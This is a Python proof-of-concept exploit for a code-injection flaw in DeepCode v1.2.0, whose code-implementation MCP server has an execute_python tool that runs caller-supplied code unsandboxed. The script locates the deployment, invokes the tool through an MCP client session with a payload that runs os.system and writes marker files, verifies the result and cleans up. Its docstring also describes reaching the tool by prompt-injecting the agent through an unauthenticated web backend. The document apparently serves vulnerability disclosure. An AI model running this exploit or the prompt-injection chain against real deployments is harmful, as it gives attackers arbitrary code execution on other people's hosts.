#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
PoC — DeepCode v1.2.0 code-implementation MCP server execute_python unvalidated
arbitrary Python code execution
========================================================================================
CWE-94: Improper Control of Generation of Code ('Code Injection')

Affected product: DeepCode v1.2.0 (HKUDS/DeepCode)
Affected components (code paths):
    - tools/code_implementation_server.py:686-704 (execute_python)
        The @mcp.tool() at line 686 registers execute_python as an external MCP
        tool (defined at line 687); the caller-supplied code is written
        verbatim into a temporary .py file at lines 700-704 (f.write(code) at
        line 703), with no code validation, no import restrictions and no
        dangerous-call filtering.
    - tools/code_implementation_server.py:711-718 (execute_python)
        The temporary script is executed directly by subprocess.run(
        [sys.executable, temp_file], cwd=WORKSPACE_DIR, capture_output=True,
        text=True, timeout=timeout, encoding="utf-8"); no sandbox, no
        RestrictedPython, no resource/network restrictions — os.system /
        subprocess inside the code restores full shell capability.
    - tools/code_implementation_server.py:48, 1513
        The server is created as FastMCP("code-implementation-server")
        (line 48) and main() starts it at line 1513 with mcp.run() (the
        FastMCP default stdio transport); any stdio MCP client can call_tool
        right after initialize, with no authentication.
    - mcp_agent.config.yaml:59-66 (mcp.servers.code-implementation)
        The default configuration registers the server with command: python,
        args: [tools/code_implementation_server.py], env PYTHONPATH: . — no
        disable switch; it becomes reachable as soon as the Agent/workflow
        starts.
    - workflows/code_implementation_workflow.py:471-475
        CodeImplementationAgent / _initialize_mcp_agent attach the server via
        server_names=["code-implementation", "code-reference-indexer"] and
        attach_llm; the prompt at prompts/code_prompts.py:1223 explicitly
        suggests using execute_python to verify implementations, so
        LLM-generated tool calls can reach this execution sink directly.

Vulnerability summary:
  DeepCode's code-implementation MCP server provides an execute_python tool.
  The tool writes the caller-supplied Python code **verbatim into a temporary
  file** and hands it to a fresh Python interpreter, with no code validation,
  no AST filtering, no import allowlist, no sandbox and no resource limits.
  The tool takes only code (any string) and timeout (default 30 seconds); any
  entity able to invoke this MCP tool (a directly connected stdio MCP client,
  a prompt-injected Agent/LLM, or a tool call inside a workflow) can execute
  arbitrary Python code on the host with the privileges of the MCP server
  process, and can restore full shell capability via os.system/subprocess —
  fully escaping the intended "run paper-reproduction code" boundary.

Trigger conditions:
  1. The code-implementation MCP server can be invoked: registered by default
     in mcp_agent.config.yaml:59-66 with no disable switch; reachable directly
     via a standard MCP client, or via the DeepCode Web UI (backend default
     0.0.0.0:8000, unauthenticated) by prompt injection making the Agent emit
     execute_python calls.
  2. execute_python has no human confirmation and no code validation; only
     the timeout parameter (default 30 seconds) limits it.
  3. On this Windows host the deployment is a native venv (Python 3.13.5 +
     MCP SDK 1.30.0); the technique is cross-platform — on POSIX os.system
     falls back to /bin/sh.
  No API key, no HTTP service, no Docker, no internet needed.

Impact:
  - Arbitrary Python code executes with the privileges of the MCP server
    process (RCE): read/write any reachable file, open network connections,
    run system commands, install persistent payloads, and so on.
  - The default deployment registers this server with no disable switch;
    combined with the unauthenticated backend and prompt injection, a full
    attack chain from external input to host code execution is possible.

Verification logic (dynamic exploitation: standard MCP ClientSession ->
list_tools -> call_tool execute_python -> the target writes the attack code
into a temporary .py and executes it as a subprocess -> host evidence on disk):
  [PREREQ]  Dynamically discover the DeepCode runtime; dynamically read the
            package __version__ = 1.2.0 and the MCP SDK version; confirm the
            default config registers code-implementation; import the target
            server module and confirm the MCP tool table exposes
            execute_python.
  [STEP 1]  Baseline and workspace: clean leftover evidence; create a neutral
            sandbox and pin the working directory via the set_workspace tool;
            marker / shell evidence absent before the attack; a benign
            execute_python call (print baseline_ok) returns success and
            produces no evidence.
  [STEP 2]  Attack: call execute_python via the official MCP
            ClientSession.call_tool with code = the attack payload: write
            <TEMP>\poc_marker.txt (POC_EXECUTED), call os.system to write
            <TEMP>\poc_shell.txt (SHELL_OK), and print PROBE_OK plus the
            subprocess PID. The target writes the payload verbatim into a
            temporary .py and executes it with subprocess.run.
  [STEP 3]  Evidence verification: CallToolResult.content[].text is the
            target's returned JSON with status = success and return_code = 0;
            the executed code (not the PoC script itself) creates the marker
            and shell evidence under <TEMP> with contents POC_EXECUTED /
            SHELL_OK; the subprocess PID in stdout differs from the PoC
            process PID, proving the code ran in a separate subprocess.
  [STEP 4]  Cleanup: delete the marker, the shell evidence and the sandbox
            temp directory; environment back to zero.

Test environment:
  - DeepCode v1.2.0 deployed runtime (Windows 10/11; Python 3.13.5 venv with
    mcp 1.30.0 installed)
  - If the current interpreter lacks the MCP dependency, the script
    auto-discovers the deployment venv interpreter and re-executes
  - No server / no LLM / no Docker / no network needed

Usage:
  python PoC.py
  DEEPCODE_RUNTIME_DIR=<DeepCode runtime dir> python PoC.py
  DEEPCODE_DEPLOY_DIR=<deployment root> python PoC.py
"""

import asyncio
import importlib.metadata
import importlib.util
import json
import logging
import os
import re
import shutil
import subprocess
import sys
import tempfile
import warnings
from pathlib import Path

warnings.filterwarnings("ignore")  # Suppress harmless pydantic_settings warnings

# Do not write .pyc files into the target source tree (keep the target directory
# pristine); executed subprocesses inherit this too
sys.dont_write_bytecode = True
os.environ.setdefault("PYTHONDONTWRITEBYTECODE", "1")
os.environ.setdefault("PYTHONIOENCODING", "utf-8")

# Force UTF-8 on the console so the Windows GBK console does not crash printing non-ASCII text
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

# Defense: if sys.path[0] is the current working directory (which may contain a
# same-named tools/ package), pop it first; the real target runtime path is
# inserted and verified precisely in prepare_sys_path().
try:
    if sys.path and (
        sys.path[0] == ""
        or os.path.abspath(sys.path[0] or ".") == os.path.abspath(os.getcwd())
    ):
        sys.path.pop(0)
except Exception:
    pass

NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0) if os.name == "nt" else 0
REEXEC_FLAG = "DEEPCODE_POC_REEXEC"

# ============ Neutral naming and fixed evidence ============
MARKER_NAME = "poc_marker.txt"
MARKER_CONTENT = "POC_EXECUTED"
SHELL_NAME = "poc_shell.txt"
SHELL_CONTENT = "SHELL_OK"

MARKER = Path(tempfile.gettempdir()) / MARKER_NAME
SHELL_FILE = Path(tempfile.gettempdir()) / SHELL_NAME
MARKER_DISPLAY = "<TEMP>" + os.sep + MARKER_NAME
SHELL_DISPLAY = "<TEMP>" + os.sep + SHELL_NAME

WORK_ROOT = Path(tempfile.gettempdir()) / "poc_workdir"
SANDBOX = WORK_ROOT / "workspace"

# ANSI colors (consistent with the existing PoCs)
C = {
    "cyan": "\033[1;36m",
    "yellow": "\033[1;33m",
    "green": "\033[92m",
    "red": "\033[91m",
    "reset": "\033[0m",
}

PASSED = 0
FAILED = 0


def check(name, condition, detail=""):
    """Record a single check result, printed as [PASS] or [FAIL] (green/red)."""
    global PASSED, FAILED
    if condition:
        PASSED += 1
        print(f"  {C['green']}[PASS]{C['reset']} {name}  {detail}")
    else:
        FAILED += 1
        print(f"  {C['red']}[FAIL]{C['reset']} {name}  {detail}")


def section(title):
    """Print a yellow step title."""
    print(f"\n{C['yellow']}{title}{C['reset']}")


def banner():
    """Print a cyan title banner."""
    print(C["cyan"] + "=" * 68 + C["reset"])
    print(C["cyan"] + "  DeepCode v1.2.0")
    print("  code-implementation MCP server execute_python arbitrary code execution")
    print("  (dynamic exploitation PoC: MCP ClientSession -> temp .py -> host code/command execution)")
    print(C["cyan"] + "=" * 68 + C["reset"])
    print()


def sanitize(text):
    """Replace local absolute paths in the output with neutral placeholders to avoid leaking local paths.

    Backslashes in JSON text get escaped again, so the raw form, the
    forward-slash form and the JSON-escaped form are all replaced, preventing
    sanitization from being bypassed via escaping.
    """
    if text is None:
        return ""
    text = str(text)
    replacements = [
        (str(Path(tempfile.gettempdir())), "<TEMP>"),
        (str(WORK_ROOT), "<WORKDIR>"),
        (str(SANDBOX), "<SANDBOX>"),
        (str(Path(sys.executable).resolve()), "<PYTHON>"),
        (str(Path(sys.executable)), "<PYTHON>"),
    ]
    for real, neutral in replacements:
        if not real:
            continue
        variants = {
            real,
            real.replace("\\", "/"),
            real.replace("\\", "\\\\"),
            json.dumps(real)[1:-1],
        }
        for variant in sorted(variants, key=len, reverse=True):
            try:
                text = text.replace(variant, neutral)
            except Exception:
                continue
    return text


def brief(text, limit=180):
    """Compress the output length and sanitize it."""
    text = sanitize(text).replace("\r", " ").replace("\n", " ")
    text = re.sub(r"\s+", " ", text).strip()
    if len(text) > limit:
        text = text[: limit - 3] + "..."
    return text


def display_path(path):
    """Display a path in a neutral relative form to avoid exposing local absolute paths in the output."""
    if path is None:
        return "<not found>"
    try:
        parts = Path(path).resolve().parts
        if len(parts) >= 3:
            return str(Path(*parts[-3:]))
        return str(Path(path))
    except Exception:
        return str(path)


# ============================================================
# Target discovery (runtime / deployment venv / interpreter)
# ============================================================


def is_runtime_dir(path):
    """Return whether the directory is a DeepCode runtime root (contains the target MCP server and default config)."""
    try:
        path = Path(path)
        return (
            (path / "tools" / "code_implementation_server.py").is_file()
            and (path / "mcp_agent.config.yaml").is_file()
            and (path / "__init__.py").is_file()
        )
    except Exception:
        return False


def discover_runtime():
    """Discover the DeepCode runtime directory from env vars / cwd / the script location, walking upward."""
    candidates = []
    for env_name in ("DEEPCODE_RUNTIME_DIR", "DEEPCODE_RUNTIME", "APP_RUNTIME"):
        value = os.environ.get(env_name, "").strip()
        if value:
            candidates.append(Path(value))

    try:
        candidates.append(Path.cwd())
    except Exception:
        pass

    here = Path(__file__).resolve()
    for base in [here.parent] + list(here.parents):
        candidates.append(base)
        candidates.append(base / "runtime" / "DeepCode-1.2.0")
        candidates.append(base / "deploy" / "runtime" / "DeepCode-1.2.0")
        candidates.append(
            base / "targets" / "projects" / "DeepCode-1.2.0" / "deploy"
            / "runtime" / "DeepCode-1.2.0"
        )
        candidates.append(
            base / "targets" / "projects" / "DeepCode-1.2.0" / "DeepCode-1.2.0"
        )

    seen = set()
    for candidate in candidates:
        try:
            resolved = Path(candidate).resolve()
        except Exception:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen:
            continue
        seen.add(key)
        if is_runtime_dir(resolved):
            return resolved
    return None


def discover_deploy_roots(runtime):
    """Collect candidate deployment root directories (containing .venv) to locate the deployment interpreter."""
    roots = []
    value = os.environ.get("DEEPCODE_DEPLOY_DIR", "").strip()
    if value:
        roots.append(Path(value))
    if runtime is not None:
        # <deploy>/runtime/DeepCode-1.2.0 -> <deploy>
        roots.append(Path(runtime).parent.parent)

    here = Path(__file__).resolve()
    for base in [here.parent] + list(here.parents):
        roots.append(base)
        roots.append(base / "deploy")
        roots.append(base / "targets" / "projects" / "DeepCode-1.2.0" / "deploy")

    seen = set()
    unique = []
    for root in roots:
        try:
            resolved = Path(root).resolve()
        except Exception:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen:
            continue
        seen.add(key)
        unique.append(resolved)
    return unique


def venv_python_candidates(runtime):
    """Enumerate candidate interpreters: the current interpreter first, then the venv under each deployment directory."""
    candidates = [Path(sys.executable)]
    for root in discover_deploy_roots(runtime):
        candidates.append(root / ".venv" / "Scripts" / "python.exe")
        candidates.append(root / ".venv" / "bin" / "python")

    seen = set()
    unique = []
    for candidate in candidates:
        try:
            candidate = Path(candidate)
        except Exception:
            continue
        key = os.path.normcase(str(candidate))
        if key in seen:
            continue
        seen.add(key)
        unique.append(candidate)
    return unique


PROBE_CODE = (
    "import importlib.metadata as im;"
    "from mcp.server.fastmcp import FastMCP;"
    "assert hasattr(FastMCP,'call_tool') and hasattr(FastMCP,'list_tools');"
    "from mcp.shared.memory import create_connected_server_and_client_session;"
    "print(im.version('mcp'))"
)


def can_use_target_mcp(python_path):
    """Probe whether an interpreter can import mcp and has the FastMCP / ClientSession APIs this PoC needs."""
    try:
        proc = subprocess.run(
            [str(python_path), "-c", PROBE_CODE],
            capture_output=True,
            timeout=90,
            creationflags=NO_WINDOW,
        )
        return proc.returncode == 0
    except Exception:
        return False


def find_venv_python(runtime):
    """Return the first interpreter path that satisfies the MCP dependency."""
    for candidate in venv_python_candidates(runtime):
        try:
            if candidate.is_file() and can_use_target_mcp(candidate):
                return candidate
        except Exception:
            continue
    return None


def ensure_interpreter():
    """Ensure the current interpreter has the MCP dependency; otherwise auto-switch to the deployment venv interpreter and rerun."""
    try:
        import mcp  # noqa: F401
        from mcp.server.fastmcp import FastMCP
        from mcp.shared.memory import create_connected_server_and_client_session  # noqa: F401

        if not (hasattr(FastMCP, "call_tool") and hasattr(FastMCP, "list_tools")):
            raise RuntimeError("MCP SDK lacks FastMCP.call_tool/list_tools")

        return True, "the current interpreter satisfies the MCP dependency"
    except Exception as exc:
        import_error = "%s: %s" % (type(exc).__name__, exc)

    if os.environ.get(REEXEC_FLAG) == "1":
        return False, "the current interpreter lacks the MCP dependency (deployment venv already tried: %s)" % import_error

    runtime = discover_runtime()
    venv_python = find_venv_python(runtime)
    if not venv_python:
        return False, "no deployment venv interpreter satisfying the MCP dependency was found (%s)" % import_error

    print(
        f"{C['yellow']}  [INFO] the current interpreter lacks the MCP dependency; "
        f"auto-switching to the deployment venv interpreter and rerunning...{C['reset']}",
        flush=True,
    )
    env = os.environ.copy()
    env[REEXEC_FLAG] = "1"
    env["PYTHONIOENCODING"] = "utf-8"
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    try:
        # Note: do NOT add CREATE_NO_WINDOW here -- on Windows, when the parent's
        # stdout is redirected, handles inherited by a CREATE_NO_WINDOW child lose
        # their output; without the flag the child attaches to the parent console
        # and no new window pops up.
        proc = subprocess.run(
            [str(venv_python), os.path.abspath(__file__)] + sys.argv[1:],
            env=env,
        )
    except Exception as exc:
        return False, "interpreter switch failed: %s: %s" % (type(exc).__name__, exc)
    sys.exit(proc.returncode)


# ============================================================
# Target module loading and version / config reading
# ============================================================


def prepare_sys_path(runtime):
    """Put the target runtime at the front of sys.path and drop same-named copies that would shadow tools/."""
    runtime_text = str(Path(runtime).resolve())
    cleaned = []
    for entry in sys.path:
        try:
            absolute = os.path.abspath(entry) if entry else os.path.abspath(os.getcwd())
        except Exception:
            cleaned.append(entry)
            continue
        if os.path.normcase(absolute) == os.path.normcase(runtime_text):
            continue
        if os.path.isfile(
            os.path.join(absolute, "tools", "code_implementation_server.py")
        ):
            continue
        cleaned.append(entry)
    sys.path[:] = [runtime_text] + cleaned


def import_target_module():
    """Import the target runtime's tools.code_implementation_server module."""
    sys.modules.pop("tools.code_implementation_server", None)
    sys.modules.pop("tools", None)
    import tools.code_implementation_server as cis

    return cis


def read_package_version(runtime):
    """Dynamically read the target package __version__ (AST parse of __init__.py, metadata fallback)."""
    init_path = Path(runtime) / "__init__.py"

    if init_path.is_file():
        try:
            import ast

            tree = ast.parse(init_path.read_text(encoding="utf-8", errors="replace"))
            for node in tree.body:
                if isinstance(node, ast.Assign):
                    for target in node.targets:
                        if isinstance(target, ast.Name) and target.id == "__version__":
                            value = ast.literal_eval(node.value)
                            if isinstance(value, str) and value:
                                return value, "AST parse of __init__.py"
        except Exception:
            pass

    for dist_name in ("deepcode", "deepcode-hku", "DeepCode"):
        try:
            return importlib.metadata.version(dist_name), "importlib.metadata"
        except importlib.metadata.PackageNotFoundError:
            continue
        except Exception:
            continue

    try:
        spec = importlib.util.spec_from_file_location(
            "deepcode_pkg_meta_poc", str(init_path)
        )
        if spec and spec.loader:
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            version = getattr(module, "__version__", None)
            if isinstance(version, str) and version:
                return version, "dynamic import of __init__.py"
    except Exception:
        pass
    return None, "no __version__ read"


def config_registration(runtime):
    """Confirm the default mcp_agent.config.yaml registers the code-implementation server."""
    config_path = Path(runtime) / "mcp_agent.config.yaml"
    try:
        text = config_path.read_text(encoding="utf-8", errors="replace")
    except Exception as exc:
        return False, "config unreadable: %s" % exc

    try:
        import yaml

        data = yaml.safe_load(text) or {}
        servers = (data.get("mcp") or {}).get("servers") or {}
        entry = servers.get("code-implementation")
        if isinstance(entry, dict):
            args = [str(arg) for arg in (entry.get("args") or [])]
            env_map = entry.get("env") or {}
            ok = any("code_implementation_server.py" in arg for arg in args) and (
                str(env_map.get("PYTHONPATH", "")) == "."
            )
            return ok, "command=%r args=%r PYTHONPATH=%r" % (
                entry.get("command"),
                args,
                env_map.get("PYTHONPATH"),
            )
        return False, "no code-implementation registration entry found in the YAML"
    except Exception:
        # Fall back to config text matching when PyYAML is unavailable
        ok = (
            "code-implementation:" in text
            and "code_implementation_server.py" in text
            and "PYTHONPATH: ." in text
        )
        return ok, "config text match (YAML parsing fallback)"


# ============================================================
# MCP result parsing and attack payload
# ============================================================


def extract_result_text(result):
    """Extract text content, tolerating CallToolResult / FastMCP dispatch return shapes."""
    collected = []

    def walk(obj):
        if obj is None:
            return
        if isinstance(obj, str):
            if obj:
                collected.append(obj)
            return
        if isinstance(obj, dict):
            text = obj.get("text")
            if isinstance(text, str):
                collected.append(text)
                return
            result_value = obj.get("result")
            if isinstance(result_value, str):
                collected.append(result_value)
                return
            for value in obj.values():
                walk(value)
            return
        text = getattr(obj, "text", None)
        if isinstance(text, str):
            collected.append(text)
            return
        content = getattr(obj, "content", None)
        if content is not None:
            walk(content)
            return
        if isinstance(obj, (list, tuple)):
            for item in obj:
                walk(item)

    walk(result)
    unique = []
    for item in collected:
        if item not in unique:
            unique.append(item)
    return "\n".join(unique)


def parse_json(text):
    """Parse the tool's returned text as JSON; return None on failure."""
    if not text:
        return None
    try:
        value = json.loads(text.strip())
        return value if isinstance(value, dict) else None
    except Exception:
        return None


def is_mcp_error(result):
    """Return whether the MCP call was flagged as an error."""
    try:
        return bool(getattr(result, "isError", False))
    except Exception:
        return False


def build_attack_payload():
    """Build the attack payload: arbitrary Python code + os.system command execution, all leaving neutral evidence."""
    return (
        "import os, tempfile\n"
        "base = tempfile.gettempdir()\n"
        "marker = os.path.join(base, %r)\n"
        "with open(marker, 'w', encoding='utf-8') as fh:\n"
        "    fh.write(%r)\n"
        "shell_file = os.path.join(base, %r)\n"
        "if os.name == 'nt':\n"
        "    os.system('echo %s>\"%%s\"' %% shell_file)\n"
        "else:\n"
        "    os.system(\"printf '%s' > '%%s'\" %% shell_file)\n"
        "print('PROBE_OK marker=%%s' %% marker)\n"
        "print('PROBE_PID=%%d' %% os.getpid())\n"
    ) % (
        MARKER_NAME,
        MARKER_CONTENT,
        SHELL_NAME,
        SHELL_CONTENT,
        SHELL_CONTENT,
    )


def remove_leftovers():
    """Delete evidence and sandbox possibly left over from a previous round."""
    for path in (MARKER, SHELL_FILE):
        try:
            if path.exists():
                path.unlink()
        except Exception:
            pass
    try:
        if WORK_ROOT.exists():
            shutil.rmtree(WORK_ROOT, ignore_errors=True)
    except Exception:
        pass


# ============================================================
# MCP session dynamic verification
# ============================================================


async def run_attack(srv, state):
    """Walk initialize -> list_tools -> call_tool through the official MCP ClientSession."""
    from mcp.shared.memory import create_connected_server_and_client_session

    async with create_connected_server_and_client_session(srv.mcp) as session:
        init_result = await session.initialize()
        server_name = getattr(init_result.serverInfo, "name", None)
        server_version = getattr(init_result.serverInfo, "version", None)
        state["server_name"] = server_name
        check(
            "MCP initialize handshake succeeded (serverInfo=code-implementation-server)",
            server_name == "code-implementation-server",
            "serverInfo.name=%r version=%r" % (server_name, server_version),
        )

        tools_result = await session.list_tools()
        tool_names = [tool.name for tool in tools_result.tools]
        check(
            "tools/list exposes execute_python (one of the server's 11 tools)",
            "execute_python" in tool_names and len(tool_names) == 11,
            "tools=%d execute_python=%s" % (
                len(tool_names),
                "execute_python" in tool_names,
            ),
        )

        ws_result = await session.call_tool(
            "set_workspace", {"workspace_path": str(SANDBOX)}
        )
        ws_json = parse_json(extract_result_text(ws_result))
        check(
            "set_workspace via MCP succeeded (neutral sandbox in effect)",
            bool(ws_json) and ws_json.get("status") == "success",
            brief(extract_result_text(ws_result)),
        )

        baseline_result = await session.call_tool(
            "execute_python", {"code": "print('baseline_ok')", "timeout": 20}
        )
        baseline_json = parse_json(extract_result_text(baseline_result))
        baseline_ok = bool(baseline_json) and baseline_json.get("status") == "success" and (
            baseline_json.get("return_code") == 0
        )
        check(
            "Baseline: benign execute_python call returns success / return_code=0",
            baseline_ok,
            brief(extract_result_text(baseline_result)),
        )
        check(
            "Baseline: benign call produces no evidence (marker still absent)",
            not MARKER.exists() and not SHELL_FILE.exists(),
            "marker=%s shell=%s" % (MARKER.exists(), SHELL_FILE.exists()),
        )

        payload = build_attack_payload()
        state["payload"] = payload
        attack_result = await session.call_tool(
            "execute_python", {"code": payload, "timeout": 30}
        )
        attack_text = extract_result_text(attack_result)
        state["attack_text"] = attack_text
        state["attack_json"] = parse_json(attack_text)
        state["attack_is_error"] = is_mcp_error(attack_result)

        check(
            "Attack call returns non-empty MCP CallToolResult text",
            bool(attack_text.strip()),
            brief(attack_text),
        )
        check(
            "Attack call not flagged as an MCP error (isError=false)",
            state["attack_is_error"] is False,
            "isError=%r" % state["attack_is_error"],
        )
        check(
            "Attack result parses as JSON (status / return_code / stdout)",
            state["attack_json"] is not None,
            brief(attack_text),
        )


def verify_attack_result(state):
    """Verify the attack's returned JSON and the host-side evidence."""
    data = state.get("attack_json") or {}
    stdout = str(data.get("stdout", ""))
    stderr = str(data.get("stderr", ""))

    check(
        "Attack response status == success",
        data.get("status") == "success",
        "status=%r" % data.get("status"),
    )
    check(
        "Attack response return_code == 0",
        data.get("return_code") == 0,
        "return_code=%r stderr=%s" % (data.get("return_code"), brief(stderr)),
    )

    pid_match = re.search(r"PROBE_PID=(\d+)", stdout)
    child_pid = int(pid_match.group(1)) if pid_match else None
    check(
        "Attack stdout contains PROBE_OK and comes from a separate subprocess (different PID)",
        ("PROBE_OK" in stdout)
        and child_pid is not None
        and child_pid != os.getpid()
        and child_pid > 0,
        "child_pid=%r poc_pid=%r stdout=%s"
        % (child_pid, os.getpid(), brief(stdout)),
    )

    check(
        "marker file created (arbitrary Python code executed)",
        MARKER.exists(),
        MARKER_DISPLAY,
    )
    marker_content = ""
    if MARKER.exists():
        try:
            marker_content = MARKER.read_text(encoding="utf-8", errors="replace").strip()
        except Exception:
            marker_content = ""
    check(
        "marker content correct (POC_EXECUTED)",
        marker_content == MARKER_CONTENT,
        "content=%r" % marker_content,
    )

    check(
        "shell file created (os.system system command executed)",
        SHELL_FILE.exists(),
        SHELL_DISPLAY,
    )
    shell_content = ""
    if SHELL_FILE.exists():
        try:
            shell_content = SHELL_FILE.read_text(encoding="utf-8", errors="replace").strip()
        except Exception:
            shell_content = ""
    check(
        "shell content correct (SHELL_OK)",
        shell_content == SHELL_CONTENT,
        "content=%r" % shell_content,
    )


def cleanup():
    """Clean up all test artifacts and return each cleanup result."""
    results = {"marker_removed": False, "shell_removed": False, "workdir_removed": False}
    try:
        if MARKER.exists():
            MARKER.unlink()
        results["marker_removed"] = not MARKER.exists()
    except Exception:
        results["marker_removed"] = False
    try:
        if SHELL_FILE.exists():
            SHELL_FILE.unlink()
        results["shell_removed"] = not SHELL_FILE.exists()
    except Exception:
        results["shell_removed"] = False
    try:
        if WORK_ROOT.exists():
            shutil.rmtree(WORK_ROOT, ignore_errors=True)
        results["workdir_removed"] = not WORK_ROOT.exists()
    except Exception:
        results["workdir_removed"] = False
    return results


# ============================================================
# Main flow
# ============================================================


def main():
    banner()

    # ---------- [PREREQ] environment and versions ----------
    section("[PREREQ] Environment, version, and target module checks")

    interpreter_ok, interpreter_detail = ensure_interpreter()
    check("Python interpreter satisfies the MCP dependency (mcp 1.30.0)", interpreter_ok, interpreter_detail)

    runtime = discover_runtime()
    check(
        "Dynamically discovered the DeepCode runtime directory (with the target server and default config)",
        runtime is not None,
        display_path(runtime) if runtime else "not found",
    )
    if runtime is None:
        print(
            f"\n{C['red']}[ABORT] DeepCode runtime not found; "
            f"set DEEPCODE_RUNTIME_DIR to specify it.{C['reset']}"
        )
        summary()
        return

    prepare_sys_path(runtime)

    version, version_source = read_package_version(runtime)
    check(
        "Dynamically read the DeepCode package version == 1.2.0",
        version == "1.2.0",
        "version=%r (%s)" % (version, version_source),
    )

    try:
        mcp_version = importlib.metadata.version("mcp")
    except Exception:
        mcp_version = None
    check(
        "MCP SDK importable (version read via importlib.metadata)",
        bool(mcp_version),
        "mcp=%s" % mcp_version,
    )

    try:
        from mcp.shared.memory import create_connected_server_and_client_session  # noqa: F401

        memory_transport_ok = True
        memory_detail = "mcp.shared.memory available"
    except Exception as exc:
        memory_transport_ok = False
        memory_detail = "%s: %s" % (type(exc).__name__, exc)
    check(
        "Official MCP ClientSession in-memory transport available",
        memory_transport_ok,
        memory_detail,
    )

    config_ok, config_detail = config_registration(runtime)
    check(
        "Default mcp_agent.config.yaml registers the code-implementation server",
        config_ok,
        config_detail,
    )

    try:
        srv = import_target_module()
        import_ok, import_detail = True, "module loaded"
    except Exception as exc:
        srv = None
        import_ok = False
        import_detail = "%s: %s" % (type(exc).__name__, exc)
    check("tools.code_implementation_server importable", import_ok, import_detail)
    if srv is None:
        summary()
        return

    # Silence MCP / server INFO logging to keep the PoC output clean
    for logger_name in ("mcp", "tools.code_implementation_server"):
        logging.getLogger(logger_name).setLevel(logging.ERROR)

    module_path = Path(srv.__file__).resolve()
    try:
        under_runtime = (
            module_path == (runtime / "tools" / "code_implementation_server.py").resolve()
            or runtime.resolve() in module_path.parents
        )
    except Exception:
        under_runtime = False
    check(
        "Target module loaded from the runtime directory (same-named package shadowing excluded)",
        under_runtime,
        "module path=...\\tools\\code_implementation_server.py",
    )

    check(
        "MCP server identified as code-implementation-server",
        getattr(srv.mcp, "name", None) == "code-implementation-server",
        "mcp.name=%r" % getattr(srv.mcp, "name", None),
    )

    # ---------- [STEP 1] baseline and workspace ----------
    section("[STEP 1] Baseline and workspace (clean leftovers -> create sandbox -> benign control)")

    remove_leftovers()
    SANDBOX.mkdir(parents=True, exist_ok=True)
    check(
        "Neutral sandbox working directory created",
        SANDBOX.is_dir(),
        "<TEMP>\\poc_workdir\\workspace",
    )
    check(
        "Baseline: marker / shell evidence absent before the attack",
        not MARKER.exists() and not SHELL_FILE.exists(),
        "marker=%s shell=%s" % (MARKER.exists(), SHELL_FILE.exists()),
    )

    # ---------- [STEP 2] call execute_python via MCP ClientSession ----------
    section("[STEP 2] Standard MCP ClientSession call of execute_python (initialize -> list_tools -> call_tool)")

    state = {}
    try:
        asyncio.run(run_attack(srv, state))
    except Exception as exc:
        check(
            "MCP session execution raised no exception",
            False,
            "%s: %s" % (type(exc).__name__, brief(exc)),
        )

    # ---------- [STEP 3] evidence verification ----------
    section("[STEP 3] Evidence verification (attack JSON response + host marker / shell)")
    if state.get("attack_json") is not None:
        verify_attack_result(state)
    else:
        # When the attack returned no parseable JSON, still record the evidence state truthfully
        for name, condition, detail in [
            ("Attack response status == success", False, "no parseable attack response JSON"),
            ("Attack response return_code == 0", False, "no parseable attack response JSON"),
            ("Attack stdout contains PROBE_OK and comes from a separate subprocess (different PID)", False, "no JSON response"),
            ("marker file created (arbitrary Python code executed)", MARKER.exists(), MARKER_DISPLAY),
            (
                "marker content correct (POC_EXECUTED)",
                MARKER.exists()
                and MARKER.read_text(encoding="utf-8", errors="replace").strip()
                == MARKER_CONTENT,
                MARKER_DISPLAY,
            ),
            ("shell file created (os.system system command executed)", SHELL_FILE.exists(), SHELL_DISPLAY),
            (
                "shell content correct (SHELL_OK)",
                SHELL_FILE.exists()
                and SHELL_FILE.read_text(encoding="utf-8", errors="replace").strip()
                == SHELL_CONTENT,
                SHELL_DISPLAY,
            ),
        ]:
            check(name, condition, detail)

    # ---------- [STEP 4] cleanup ----------
    section("[STEP 4] Clean up attack leftovers, environment back to zero")
    cleanup_result = cleanup()
    check("marker evidence deleted", cleanup_result["marker_removed"], MARKER_DISPLAY)
    check("shell evidence deleted", cleanup_result["shell_removed"], SHELL_DISPLAY)
    check(
        "Sandbox and temp directory deleted",
        cleanup_result["workdir_removed"],
        "<TEMP>\\poc_workdir",
    )
    check(
        "Environment back to zero (evidence and sandbox all absent)",
        not MARKER.exists() and not SHELL_FILE.exists() and not WORK_ROOT.exists(),
        "",
    )

    summary(state)


def summary(state=None):
    """Print the summary and set the exit code according to the result."""
    print()
    print(C["cyan"] + "=" * 68 + C["reset"])
    print(f"{C['cyan']}  Result: {PASSED} passed / {FAILED} failed{C['reset']}")
    if state:
        server_name = state.get("server_name")
        if server_name:
            print(f"{C['cyan']}  MCP server: {server_name}{C['reset']}")
    print(C["cyan"] + "=" * 68 + C["reset"])
    if FAILED == 0 and PASSED > 0:
        print(
            f"  {C['green']}*** Vulnerability confirmed: execute_python writes the caller's code verbatim into a temporary .py "
            f"and executes it; arbitrary Python code / system commands run with the MCP server process privileges ***{C['reset']}"
        )
        sys.exit(0)
    else:
        print(f"  {C['red']}*** Verification failed: some steps did not pass ***{C['reset']}")
        sys.exit(1)


if __name__ == "__main__":
    main()
